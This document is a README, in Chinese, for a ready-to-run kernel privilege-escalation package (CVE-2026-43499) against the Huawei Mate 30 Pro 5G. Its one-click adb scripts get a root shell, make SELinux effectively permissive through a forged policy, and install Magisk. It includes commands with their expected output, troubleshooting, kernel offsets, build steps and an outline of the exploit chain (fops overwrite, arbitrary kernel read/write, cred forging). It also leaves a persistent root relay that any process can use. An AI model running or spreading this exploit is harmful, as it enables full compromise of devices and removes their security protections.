# LIO-AN00 提权复现包（CVE-2026-43499 / IonStack-HW 移植）

> 目标设备：**HUAWEI LIO-AN00**（Mate 30 Pro 5G，麒麟 990 5G）
> 系统：HarmonyOS 4.2.0.136（`104.2.0.136C00`），内核 **Linux 5.10.43**（构建 2025-09-30）
> 产出：uid=0 root shell（resident relay）+ SELinux 行为层 permissive + Magisk 31.1 live 安装 + `su`
> 源码工程：`../lion-port/`　　踩坑与适配过程：`../docs/AN00-适配分析.md`、`../docs/lion-port踩坑总记录.md`

## 0. 脚本一览

**Linux（推荐）**

| 脚本 | 作用 |
|---|---|
| `linux/oneclick_an00.sh [轮数] [模块zip]` | **提权 + 装 Magisk**，失败自动重启重试 |

**Windows**

| BAT | 作用 |
|---|---|
| `一键root.bat` | **提权 + 装 Magisk**（合并，自动重试，日志 `logs\oneclick_*.log`） |
| `模块加载器.bat` | 拖入模块 zip 安装 |
| `soft_reboot.bat` | 软重启框架（Magisk 不丢） |
| `00_check.bat` | 状态检查 |
| `10_root.bat <命令>` | 以 root 执行一条命令 |

## 1. 前置条件

- 已解锁屏幕、已开 USB 调试、`adb devices` 能看到设备
- **不需要** root / 解锁 bootloader / TWRP
- 每次**开机后**都要重跑一次（live 安装，重启失效）

## 2. 跑

```bash
# Linux
bash repro/linux/oneclick_an00.sh 3
```

```bat
:: Windows
repro\一键root.bat
```

脚本会：推 payload → 跑 exploit → 校验判据（不满足则重启重试）→ 装 Magisk → 授权。

## 3. 成功判据（务必逐条确认）

```
adb shell '/data/local/tmp/hu -c id'
# uid=0(root) gid=0(root) groups=0(root),1000(system),2000(shell)

adb shell 'su -c id'
# uid=0(root) gid=0(root) groups=0(root),1000(system),2000(shell)

adb shell 'su -c "magisk -v"'
# 31.1:MAGISK:R

# permissive 的唯一可靠判据（不要看 getenforce，它恒显示 Enforcing）
adb shell '/data/local/tmp/hu -c "mkdir -p /data/local/tmp/m; mount -t tmpfs none /data/local/tmp/m && echo MOUNT_OK"'
# MOUNT_OK
```

exploit 成功的日志特征（三行必须同时出现）：

```
[+] hvc3: redirect live (nprim=3816 nodes=10 ALL permissive)
[+] pipe-physrw-summary ... root=1 ...
[+] exploit completed attempt=1/8 ...
```

## 4. 日常使用

```bash
# 单条命令
adb shell '/data/local/tmp/hu -c id'
# 多条 / 含特殊字符：写成脚本推上去
adb shell '/data/local/tmp/hu -f /data/local/tmp/xxx.sh'
# 装模块（不需要管理器）
adb shell 'su -c "magisk --install-module /data/local/tmp/mod.zip"'
```

## 5. Magisk live 安装

一键（脚本内已包含）或手动：

```bash
adb shell '/data/local/tmp/hu sh /data/local/tmp/magisk-adb/setup.sh up'
adb shell 'su -c "magisk -v"'    # 31.1:MAGISK:R
```

安装脚本会 `stop` / `start` 一次 zygote（屏幕会闪 20~40 秒），并把 Magisk 装进 tmpfs
（`/debug_ramdisk`），不改 boot.img、不写系统分区。

**两个必须知道的坑**：

1. **`zygisk` 必须保持 0** ★
   `magisk.db` 里若残留 `zygisk=1`，magiskd 每次启动都会去注入 zygote，在本方案的
   fake-policydb 环境下会把整机卡死（实测两次）。装完确认：
   ```bash
   adb shell 'su -c "magisk --sqlite \"SELECT * FROM settings\""'   # 必须是 zygisk|0
   ```
2. **`magisk --stop` 会卸载 `/debug_ramdisk` 的 tmpfs**，把 live 安装整个毁掉
   （不是只停 daemon）。想重启 magiskd 只能重新跑一次安装脚本，别事后 `--stop`。

## 6. 软重启（装完模块后用这个，别用 `adb reboot`）

```bash
adb shell 'su -c "setprop sys.boot_completed 0; stop"'
sleep 2
adb shell 'su -c "magisk --post-fs-data"'
adb shell 'su -c "start"'
# 等 sys.boot_completed=1，再确认 magiskd / su
```

内核 uptime 不归零 = 确实是软重启，Magisk 不会丢。

## 7. 故障排查

| 输出 | 含义 | 处理 |
|---|---|---|
| `CFI ENOTTY` / `probe SET_NAME=-1/25` | exp64 写落地了，但 fake_fops 页没保住（页回收是概率性的） | **必须重启**，同 boot 不能重试 |
| `misc_fops mismatch ret=0` | 写原语没落地（stamp/trigger 未完成） | 同 boot 可重试 |
| `leak failed` / `died before CFI` | KernelSnitch 泄漏失败 | 正常概率现象；连续失败请冷却 10~15 分钟 |
| `redirect never reached` | CFI 过了但 hvc3 前崩 | 看 `logs/` 里最后一行 |
| `device offline` | panic 重启中 | 等 `sys.boot_completed=1` |
| `mount failed` | permissive 没生效 | 确认输出里有 `redirect live` |
| 打开管理器卡死 | 多半是 `zygisk=1` 残留 | 强重启 → 改 db 为 0（见 §5） |

**成功率**：单轮约 30~50%（瓶颈是 KernelSnitch 侧信道 + exp64 页保持），3 轮重启重试约 70~85%。
设备刚冷却、刚重启时最高。

## 8. 已知限制

1. **每次 boot 都要重跑**（slide / sid / boot_id / 运行时地址全变）。
2. **不要中途杀进程**：relay 依赖 exp64 子进程保持 payload 页，进程没了 root 通道即失效。
3. **`getenforce` 仍显示 Enforcing** —— 设计如此（fake policydb 的 permissive_map），不是失败。
4. **Zygisk / LSPosed 在 5G 上未启用**（见 §5 坑 1）。
5. **KernelSU 不可用**：本机内核无 `CONFIG_KPROBES`，官方 LKM 依赖 kprobe → 加载失败；
   LSM 版 `.ko` 能加载但 uapi 与可用 `ksud` 不匹配。要走 KSU 只能改源码走 LSM hook 模式。

## 9. 原理一页版

```
1) KernelSnitch 泄漏一个 order-3 mm_struct 页 -> exp64 用它做 payload
2) exp64 stamp + trigger：rb_erase 把 ashmem_misc.fops 改写成 fake_fops（payload 页里的表）
3) 打开 ashmem 得到 configfs 任意读写通道（伪造 configfs_buffer：16MB 块寻址）
4) fk3：fork + unshare(CLONE_NEWUSER) 拿到一个 cred 对象（fobj），
   parent 用 configfs 把 fobj 改写成 uid=0 / 全 caps / user_ns=init
5) HKIP：fork 前先 setresuid(0) 让自己位合法置位（否则 uid=0 进程 fork 必 BUG）
6) worker 走 gid0 两阶段 setresuid（enroll -> r1 -> r2），把 cred 换成真 slab 对象
7) hvc3：伪造 selinux_policy（sidtab 用真的 + policydb 头部副本 + permissive_map 全 1），
   先 flush AVC/audit，再把 state.policy 指向它 -> 全系统 permissive
8) relay（worker 自己，不 fork）部署 hu 客户端并常驻，服务 abstract socket
9) 之后任意进程执行 hu -c / hu -f 即等于 root 执行
```

关键坑（详细见 `../docs/lion-port踩坑总记录.md`）：

- redirect 必须写 `fake`（写 `fake+8` 会让内核把 policydb 首字段当 sidtab 指针 → 随机崩）
- 5G 的 `struct rt_mutex_waiter` 带厂商字段（`qos@0x40`/`flag@0x44`），prio/deadline 在 0x48/0x50

## 10. 重新编译

```bash
make -C lion-port PROJECT=LIO-AN00 NDK_ROOT=/path/to/android-ndk-r29
# 产物: lion-port/build/LIO-AN00/bin/{cve-2026-43499, cve-exp64, hu}
```

```bat
cd lion-port
set ANDROID_NDK_HOME=C:\android-ndk-r29
build_all.bat
```

把产物拷回 `repro/bin/` 即可（`cve-exp64` 已内嵌进主程序，无需单独 push）。

## 11. 关于 4G（LIO-AL00）

4G 是**另一个内核 build**，偏移与 5G 不通用（`ashmem_misc.fops` 差 0x640、
`selinux_state` 差 0x20、`rt_mutex_waiter` 布局也不同）。
4G 目标仍保留在 `lion-port/src/targets/LIO-AL00/`，构建 `make PROJECT=LIO-AL00`；
4G 时代的踩坑记录与验证见 `../docs/lion-port踩坑总记录.md`、`VERIFIED.md`。
